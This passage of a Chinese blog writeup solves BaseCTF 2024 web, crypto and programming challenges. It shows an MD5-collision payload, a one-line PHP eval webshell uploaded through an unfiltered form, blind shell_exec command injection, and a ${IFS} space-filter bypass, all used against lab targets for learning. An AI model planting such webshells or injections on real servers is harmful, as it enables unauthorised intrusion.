url编码 %F3L%27sZ%AF%89fS%F7%A7g-%9E2My%9AT%8Bbrs%07%19%CA8%FD%17%1A%BA%FD%BA%AB%03%EE%DCc%E8Zo%BC%F5a%EB%9D%1AO%A2%ECB%E0%83W%84%DB%C3%7C%0BKK8%DA%3D%3F%5C%D2%0A%02%5E%AE%0B%BF%C8%9AE%26%89%2FW%AFuY%60t%9B%01%E2%AD%C3%10P%9B_H%A8%CF%7D%18%24%9F%06%93%3C5%3F%C4%3Ah+%EE%D4%86%B6%F4%5E%40%19%C4%80%91%82%FB%A2%D9h%C7%40

二进制md5加密 f2038bd4ac2833e87fd0ad8b5261c9ff
url编码 %F3L%27sZ%AF%89fS%F7%A7g-%9E2My%9AT%0Bbrs%07%19%CA8%FD%17%1A%BA%FD%BA%AB%03%EE%DCc%E8Zo%BC%F5a%EB%1D%1BO%A2%ECB%E0%83W%84%DB%C3%7C%0B%CBK8%DA%3D%3F%5C%D2%0A%02%5E%AE%0B%BF%C8%9AE%26%89%2FW%AFuY%E0t%9B%01%E2%AD%C3%10P%9B_H%A8%CF%7D%18%24%9F%06%93%3C5%3F%C4%3Ah%A0%ED%D4%86%B6%F4%5E%40%19%C4%80%91%82%FB%22%D9h%C7%40
```

然后把两个url编码放到hackbar里，进行POST请求，本来就可以得到flag了，结果！！！

![](./images/42.webp)

不对啊！！！思路是正确的为啥出不来，没办法自己搞不定就去问人了

![](./images/43.webp)

然后我打开了我的Burpsuite，再发送一下我的请求，然后就可以了

这波Hackbar背大锅

![](./images/44.webp)

#### 补充：md5全等绕过的第二种做法

传入`name2[]=1`和`password2[]=3`（数字随意）也可以绕过，因为md5传入数组的时候，返回结果都是`null`

### A Dark Room

文字游戏 玩得开心！

打开来是个网页，我一开始以为真的要从文字游戏里面找线索，结果一按F12

![](./images/45.webp)

好吧，这就得到flag了

### upload

快来上传你最喜欢的照片吧~ 等下,这个 php 后缀的照片是什么?

这里提示我们了是文件上传没有进行严格的过滤而导致的漏洞，我们直接生成一个webshell，我这里用的是哥斯拉

![](./images/46.webp)

生成了一个`webshell.php`文件，内容如下

```php
<?php
eval($_POST["pass"]);
```

上传后可以看到源码

```php
<?php
error_reporting(0);
if (isset($_FILES['file'])) {
    highlight_file(__FILE__);
    $file = $_FILES['file'];
    $filename = $file['name'];
    $filetype = $file['type'];
    $filesize = $file['size'];
    $filetmp = $file['tmp_name'];
    $fileerror = $file['error'];

    if ($fileerror === 0) {
        $destination = 'uploads/' . $filename;
        move_uploaded_file($filetmp, $destination);
        echo 'File uploaded successfully';
    } else {
        echo 'Error uploading file';
    }
}
?>
<!DOCTYPE html>
<html lang="en">

<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>上传你喜欢的图片吧！</title>
</head>

<body>
    <form action="" method="post" enctype="multipart/form-data">
        <input type="file" name="file">
        <button type="submit">上传！</button>
    </form>
    <?php
    $files = scandir('uploads');
    foreach ($files as $file) {
        if ($file === '.' || $file === '..') {
            continue;
        }
        echo "<img src='uploads/$file' style=\"max-height: 200px;\" />";
    }
    ?>
</body>

</html>
```

发现上传后的文件在`uploads`文件夹里，且没有被改名字，直接打开蚁剑进行连接

![](./images/47.webp)

可以在根目录下找到flag文件，打开就能看到flag了

![](./images/48.webp)

### 一起吃豆豆

进来是个吃豆人游戏，但是看了一下js，发现有11关，那当然不可能让你把十一关都打完啦

![](./images/49.webp)

#### 第一种做法：修改通关条件

在js中，我找到了判断通关的条件，我把其中的小于号改为大于号，即场内有豆子即判定为通关

![](./images/50.webp)

然后就达到了跳关的目的，拿到了Flag

![](./images/51.webp)

#### 第二种做法：直接找到通关信息

搜索“结束”这个关键词，可以看到结束页面的信息

![](./images/52.webp)

把结束页面经过Base64编码的消息拿去解码就可以得到flag了

![](./images/53.webp)

### 你听不到我的声音

我要执行 shell 指令啦! 诶? 他的输出是什么? 为什么不给我?

进来是PHP源码

```php
<?php
highlight_file(__FILE__);
shell_exec($_POST['cmd']);
```

因为`shell_exec`是没有回显的，所以我们在这里运行shell命令就跟题目描述一样不给输出，我们可以用输出到文件的方式来得到我们的输出

我们先传入`cmd=find / -iname "flag" > output.txt`，通过`>`来把输出写到`output.txt`里面去，我们再去访问`output.txt`

![](./images/54.webp)

于是我们知道了flag在`/flag`文件内，再给它读出来，就成功拿到flag了

![](./images/55.webp)

### 数学大师

Kengwang 的数学特别差, 他的计算器坏掉了, 你能快速帮他完成数学计算题吗?

> 每一道题目需要在 5 秒内解出, 传入到 `$_POST['answer']` 中, 解出 50 道即可, 除法取整

说白了就是写脚本，写个脚本算出来然后提交就行了

```python
import httpx

client = httpx.Client()
url = "http://challenge.basectf.fun:30394/"

response = client.get(url)
print(response.text)
formula = response.text.split(" ")[-1].replace("?", "").replace("×", "*").replace("÷", "//")

while True:
    response = client.post(
        url,
        data={
            "answer": eval(formula)
        }
    )
    formula = response.text.split(" ")[-1].replace("?", "").replace("×", "*").replace("÷", "//")
    if "{" in response.text and "}" in response.text:
        print(response.text)
        break
    else:
        print(response.text)
```

![](./images/56.webp)

### RCEisamazingwithspace

RCEisreallingamazingwithoutaspacesoyoushouldfindoutawaytoreplacespace

说人话就是禁用了空格，从代码也能看出来

```php
<?php
highlight_file(__FILE__);
$cmd = $_POST['cmd'];
// check if space is present in the command
// use of preg_match to check if space is present in the command
if (preg_match('/\s/', $cmd)) {
    echo 'Space not allowed in command';
    exit;
}

// execute the command
system($cmd);
```

这里就要涉及到RCE的空格过滤绕过了，我们用到`${IFS}`来充当空格，因为这个变量在Linux系统里面默认指向空格（可参考下图GPT的解释）

![](./images/57.webp)

所以就可以构建出下面这样的payload来搜索`flag`的位置

![](./images/58.webp)

然后把它cat出来就可以了，cat这里我用的是第二种表示方法，即`$IFS$9`

![](./images/59.webp)

## Crypto

### helloCrypto

> 第一步，装好python；第二步，学会装库。

附件是Python代码，直接反着来就行了

```python
from Crypto.Util.number import long_to_bytes
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

# 已知的 key 和 ciphertext
key1 = 208797759953288399620324890930572736628
ciphertext = b'U\xcd\xf3\xb1 r\xa1\x8e\x88\x92Sf\x8a`Sk],\xa3(i\xcd\x11\xd0D\x1edd\x16[&\x92@^\xfc\xa9(\xee\xfd\xfb\x07\x7f:\x9b\x88\xfe{\xae'

# 将 key1 转换为字节
key = long_to_bytes(key1)

# 创建 AES 解密器
my_aes = AES.new(key=key, mode=AES.MODE_ECB)

# 解密并取消填充
plaintext = unpad(my_aes.decrypt(ciphertext), AES.block_size)

# 输出解密后的明文
print(plaintext.decode())
```

![](./images/60.webp)

### ez_rsa

下载下来还是Python代码

```python
from Crypto.Util.number import *
import gmpy2
m=bytes_to_long(b'BaseCTF{th1s_is_fake_fl4g}')
e=65537
p=getPrime(512)
q=getPrime(512)
n=p*q
not_phi=(p+2)*(q+2)
c=pow(m,e,n)

print(n)
print(not_phi)
print(c)

'''
96557532552764825748472768984579682122986562613246880628804186193992067825769559200526147636851266716823209928173635593695093547063827866240583007222790344897976690691139671461342896437428086142262969360560293350630096355947291129943172939923835317907954465556018515239228081131167407674558849860647237317421
96557532552764825748472768984579682122986562613246880628804186193992067825769559200526147636851266716823209928173635593695093547063827866240583007222790384900615665394180812810697286554008262030049280213663390855887077502992804805794388166197820395507600028816810471093163466639673142482751115353389655533205
37077223015399348092851894372646658604740267343644217689655405286963638119001805842457783136228509659145024536105346167019011411567936952592106648947994192469223516127472421779354488529147931251709280386948262922098480060585438392212246591935850115718989480740299246709231437138646467532794139869741318202945
'''
```

题目里特意告诉你那个是`not_phi`，然而我们可以算出`phi_n`

![](./images/61.webp)

所以我们可以得到

然后写成代码就行了

```python
from Crypto.Util.number import long_to_bytes
from sympy import mod_inverse

e = 65537
n = 96557532552764825748472768984579682122986562613246880628804186193992067825769559200526147636851266716823209928173635593695093547063827866240583007222790344897976690691139671461342896437428086142262969360560293350630096355947291129943172939923835317907954465556018515239228081131167407674558849860647237317421
not_phi = 96557532552764825748472768984579682122986562613246880628804186193992067825769559200526147636851266716823209928173635593695093547063827866240583007222790384900615665394180812810697286554008262030049280213663390855887077502992804805794388166197820395507600028816810471093163466639673142482751115353389655533205
c = 37077223015399348092851894372646658604740267343644217689655405286963638119001805842457783136228509659145024536105346167019011411567936952592106648947994192469223516127472421779354488529147931251709280386948262922098480060585438392212246591935850115718989480740299246709231437138646467532794139869741318202945

# 计算 φ(n)
phi_n = (3 * n - not_phi + 6) // 2
print("φ(n):", phi_n)

# 计算私钥 d
d = mod_inverse(e, phi_n)

if d:
    # 解密消息
    m = pow(c, d, n)

    # 将解密后的长整型数转换为字节
    flag_bytes = long_to_bytes(m)
    print("解密后的消息:", flag_bytes.decode())
else:
    print("无法计算私钥 d。")
```

![](./images/62.webp)

## PPC (Practical Programming and Coding)

### BaseCTF 崩啦 - 导言

> 本题为系列题目, 请按照题目名称中顺序进行解答获得最佳体验

---

**悲报~ BaseCTF 崩溃啦!**

7w 条提交记录, 服务器顶不住计算排行榜的压力, 崩溃啦!

Kengwang 拼尽全力抢救下来了数据和日志, 他悬赏了几个 Flag, 找到人能够对这些数据进行处理.

此题目为导言题, 请下载附件, 阅读其中的 `readme.txt`, 系列题目的附件不变动

![](./images/63.webp)

#### 数据处理

刚好导言没有什么要求，我们先过一遍数据，因为如果从json中去搜索数据的话太慢了，所以我这里用了sqlite来搜索数据，也同时利用SQL的高效性

我写了一个Python脚本来帮我进行数据的处理

```python
import sqlite3
import json
import re
from tqdm import tqdm
from datetime import datetime, timezone, timedelta

# Create database file
with open("data.db", "w", encoding="utf8") as f:
    pass

def time2ts(TIME_STRING: str) -> int:
    """
    This is a function that can convert the time expression to timestamp

    Parameter:
        TIME_STRING(str): The time string

    Returns:
        int: The timestamp of the time string
    """
    time_str = TIME_STRING
    # Transfer timestring to datetime format time
    dt = datetime.fromisoformat(time_str)
    # Change time to UTC
    timestamp = dt.timestamp()
    return timestamp

def time2tsFromSubmission(TIME_STRING: str) -> int:
    # Transfet to datetime object
    dt_naive = datetime.strptime(TIME_STRING, "%Y/%m/%d %H:%M:%S")

    # Process timezone information
    timezone_offset = timedelta(hours=8)  # +08:00 UTC+8
    dt_with_timezone = dt_naive.replace(tzinfo=timezone(timezone_offset))

    # Change to timestamp
    timestamp = dt_with_timezone.timestamp()
    return timestamp

# Create database connection
conn = sqlite3.connect("data.db")

def importChallenges(challengeFilePath: str) -> None:
    # Create challenges table
    # id(PRIMARY), name, point, endat
    command = "CREATE TABLE challenges (id TEXT PRIMARY KEY, name TEXT, point INTEGER, endat TEXT);"
    cursor = conn.cursor()
    cursor.execute(command)
    conn.commit()

    # Read challenges from file
    with open(challengeFilePath, "r", encoding="utf8") as f:
        challenges = json.loads(f.read())

    # Insert challenges one by one
    for challenge in tqdm(challenges):
        challengeId = challenge["Id"]
        challengeName = challenge["Name"]
        challengePoints = challenge["Points"]
        challengeEndAt = time2ts(challenge["EndAt"])
        command = "INSERT INTO challenges (id, name, point, endat) VALUES (?, ?, ?, ?)"
        cursor.execute(
            command, (challengeId, challengeName, challengePoints, challengeEndAt)
        )
        conn.commit()

def importFlags(flagFilePath: str) -> None:
    # Create flags table
    # flag(PRIMARY), teamId, challengeId
    command = (
        "CREATE TABLE flags (flag TEXT PRIMARY KEY, teamId TEXT, challengeId TEXT)"
    )
    cursor = conn.cursor()
    cursor.execute(command)
    conn.commit()

    # Read flags from file
    with open(flagFilePath, "r", encoding="utf8") as f:
        flags = json.loads(f.read())

    # Insert flags on by one
    for flag in tqdm(flags):
        flagContent = flag["Flag"]
        flagTeam = flag["TeamId"]
        flagChallenge = flag["ChallengeId"]
        command = "INSERT INTO flags (flag, teamId, challengeId) VALUES (?, ?, ?)"
        cursor.execute(command, (flagContent, flagTeam, flagChallenge))
        conn.commit()

def importSubmissions(submissionFilePath: str) -> None:
    # Create submission table
    # team, challenge, flag, who, ip, time
    command = "CREATE TABLE submissions (team TEXT, challenge TEXT, flag TEXT, who TEXT, ip TEXT, time INGETER)"
    cursor = conn.cursor()
    cursor.execute(command)
    conn.commit()

    # Read submission from file
    with open("submissions.log", "r", encoding="utf8") as f:
        lines = f.readlines()

    # Extract data from line and insert into database
    # [2024/8/31 15:12:50 +08:00 INF] FlagChecker: 队伍 [Aida Bartoletti] 提交题目 [[Week2] ez_crypto] 的答案 [BaseCTF{400e0fde-cc12-3cf8-fbfd-32ae7bfd60e6}] <Merl.Smitham39> @ 108.237.78.233
    for line in tqdm(lines):
        # Extract time
        time = re.search(
            r"\[\d{4}/\d{1,2}/\d{1,2} \d{1,2}:\d{1,2}:\d{1,2} \+\d{2}:\d{2} INF\]", line
        )
        time = time.group().strip("[]") if time else ""
        time = time2tsFromSubmission(time.replace(" +08:00 INF", ""))
        # Extract team name
        team = re.search(r"队伍 \[(.+?)\]", line)
        team = team.group(1) if team else ""
        # Extract challenge name
        challenge = re.search(r"题目 \[\[Week\d\](.+?)\]", line)
        week = re.findall(r"\[Week\d\]", line)[0]
        challenge = week + " " + challenge.group(1).strip() if challenge else ""
        # Extract flag
        flag = re.search(r"BaseCTF\{[^\}]+\}", line)
        flag = flag.group() if flag else ""
        # Extract who submit the flag
        who = re.search(r"<([^<>]+)> @ \d+\.\d+\.\d+\.\d+$", line)
        who = who.group(1) if who else ""
        # Extract the ip address
        ip = re.search(r" @ (\d+\.\d+\.\d+\.\d+)", line)
        ip = ip.group(1) if ip else ""
        command = "INSERT INTO submissions (team, challenge, flag, who, ip, time) VALUES (?, ?, ?, ?, ?, ?)"
        cursor.execute(command, (team, challenge, flag, who, ip, time))
        conn.commit()

def importTeamsAndUsers(teamsFilePath: str) -> None:
    # Create teams table
    # id(PRIMARY), name, member1, member2
    command = "CREATE TABLE teams (id TEXT PRIMARY KEY, name TEXT, member1 TEXT, member2 TEXT)"
    cursor = conn.cursor()
    cursor.execute(command)
    command = "CREATE TABLE users (id TEXT PRIMARY KEY, name TEXT)"
    cursor.execute(command)
    conn.commit()

    # Read teams from file
    with open(teamsFilePath, "r", encoding="utf8") as f:
        teams = json.loads(f.read())

    # Insert team data into database
    for team in tqdm(teams):
        teamId = team["Id"]
        teamName = team["Name"]
        member1 = team["Members"][0]["Id"]
        member2 = None
        command = "INSERT INTO users (id, name) VALUES (?, ?)"
        cursor.execute(
            command, (team["Members"][0]["Id"], team["Members"][0]["UserName"])
        )
        if len(team["Members"]) == 2:
            member2 = team["Members"][1]["Id"]
            cursor.execute(
                command, (team["Members"][1]["Id"], team["Members"][1]["UserName"])
            )
        command = "INSERT INTO teams (id, name, member1, member2) VALUES (?, ?, ?, ?)"
        cursor.execute(command, (teamId, teamName, member1, member2))
        conn.commit()

if __name__ == "__main__":
    importChallenges("challenges.json")
    importFlags("flags.json")
    importSubmissions("submission.log")
    importTeamsAndUsers("teams.json")
```

经过了大约40分钟，数据就成功导入到sqlite数据库了

![](./images/64.webp)

### BaseCTF 崩啦 II - 过期了?

`Damien Schroeder` 队的队长反映为什么他提交正确后却没有总分增加? 一定是过了截止时间了! 看看他有哪些题目是在截止时间后提交的吧.

请获取到他们所有在截止时间后提交的题目的 Id, 按照提交顺序进行排序, 将这些 ID 用西文逗号进行拼接, 计算其 MD5 得到值

Flag 格式: `BaseCTF{计算得到的 MD5}`

用Python写一个脚本即可，但是要注意按照提交时间排序

因为所有的题目的截止时间是一样的，所以直接按照一个题目的时间算就可以了

```python
import sqlite3
import hashlib

# Create sqlite3 connection
conn = sqlite3.connect("data.db")

def getChallengeExpireTimeFromName(challenge: str) -> int:
    # Function for getting expire time of the challenge
    cursor = conn.cursor()
    command = "SELECT endat FROM challenges WHERE name=?"
    cursor.execute(command, (challenge,))
    time = int(cursor.fetchone()[0].replace(".0", ""))
    return time

def getTeamSubmissionsFromTeamName(team_name: str) -> list:
    # Function for getting submission of the team
    cursor = conn.cursor()
    command = "SELECT time, challenge FROM submissions WHERE team=?"
    cursor.execute(command, (team_name,))
    submission_list = cursor.fetchall()
    return submission_list

def getChallengeIdFromName(challenge_name: str) -> str:
    # Function for getting challengeId from name
    cursor = conn.cursor()
    command = "SELECT id FROM challenges WHERE name=?"
    cursor.execute(command, (challenge_name,))
    challenge_id = cursor.fetchone()[0]
    return challenge_id

if __name__ == "__main__":
    # All the expire time are the same, so use one as all
    expire_time = getChallengeExpireTimeFromName("[Week3] ez_log")
    submission_list = getTeamSubmissionsFromTeamName("Damien Schroeder")
    # Get all expired challenges
    expired_challenge_list = []
    submission_list.sort(key=lambda x: x[0])  # Sort by submit time
    for submission in submission_list:
        if submission[0] > expire_time:
            print(submission[0], expire_time, submission[1])
            expired_challenge_list.append(submission[1])
    # Get all ids of expired challenges
    expired_challenge_id_list = []
    for challenge in expired_challenge_list:
        expired_challenge_id_list.append(getChallengeIdFromName(challenge))
    # Connect all the challenge ids with comma
    expired_challenge_id_string = ""
    for challenge_id in expired_challenge_id_list:
        if expired_challenge_id_string == "":
            expired_challenge_id_string += challenge_id
        else:
            expired_challenge_id_string += "," + challenge_id
    # Calculate MD5
    result = hashlib.md5(expired_challenge_id_string.encode()).hexdigest()
    print(f"BaseCTF\{{result}\}")
```

### BaseCTF 崩啦 III - 帮我查查队伍的解题

> WARNING
>
> 该系列后面的题目我放下面，因为没什么时间做了，就没有题解了

> Jailyn32: 你好, 我是 Rick Hyatt 队伍的队长, 你能帮我看看我们队伍现在还有哪些题目没有解出吗?

急急急急急急! 他们队伍有哪些题目没有解出呢?

请获取到他们所有没有做对和解出的题目的 Id, 按照题目 json 原本的顺序进行排序, 将这些 ID 用西文逗号进行拼接, 计算其 MD5 得到值

Flag 格式: `BaseCTF{计算得到的 MD5}`

### BaseCTF 崩啦 IV - 排排坐吃果果

越来越多的人来查询了，我们还是放一个排行榜出来吧

你需要对所有有效队伍的提交分数加和，按照分数从大到小排序（同分按照队伍名称字母顺序（ASCII从小到大）排序）。规定前三血 不 额外加分。可能存在得零分的队伍，这些队伍 也要 出现在结果中。

排序完成后按照 `队伍名,分数;队伍名,分数;队伍名,分数;......` 拼接，最后一个队伍分数后面不加分号，计算拼接好后的 md5 （小写）。

Flag 为: `BaseCTF{小写的md5结果}`

### BaseCTF 崩啦 V - 正义执行!

什么, 有队伍竟然在明目张胆的作弊 (提交其他队伍 Flag), 看我正义执行, 两个队伍都 ban 掉!

请找出所有**未参与**作弊的队伍, 将他们的队伍名字按照字典序排列, 使用西文逗号分割, 计算其 MD5 (全小写)

Flag 格式: `BaseCTF{MD5 值}`

### BaseCTF 崩啦 VI - 流量检测?

什么, 你居然在不同的 IP 提交了 Flag? 难道你会瞬移?

请给出所有提交的 IP 变更的队伍, 队伍名称按照字典顺序排序, 用西文逗号拼接, 计算其 MD5

Flag 格式: `BaseCTF{计算出来的 MD5}`

  [![](https://assets.bili33.top/img/MoeCTF-2024/MoeCTF2024.avif)

  上一篇 MoeCTF2024 个人Writeup](/posts/moectf2024-writeup)   [![](./images/65.webp)

  下一篇 记录一次Sound Voltex Exceed Gear和Sound Voltex Vivid Wave的初始化](/posts/sdvx-setup)

## Comments

留下你的见解与看法吧🎉

评论区准备中… 正在加载评论… 评论加载失败，请重试。  重新加载
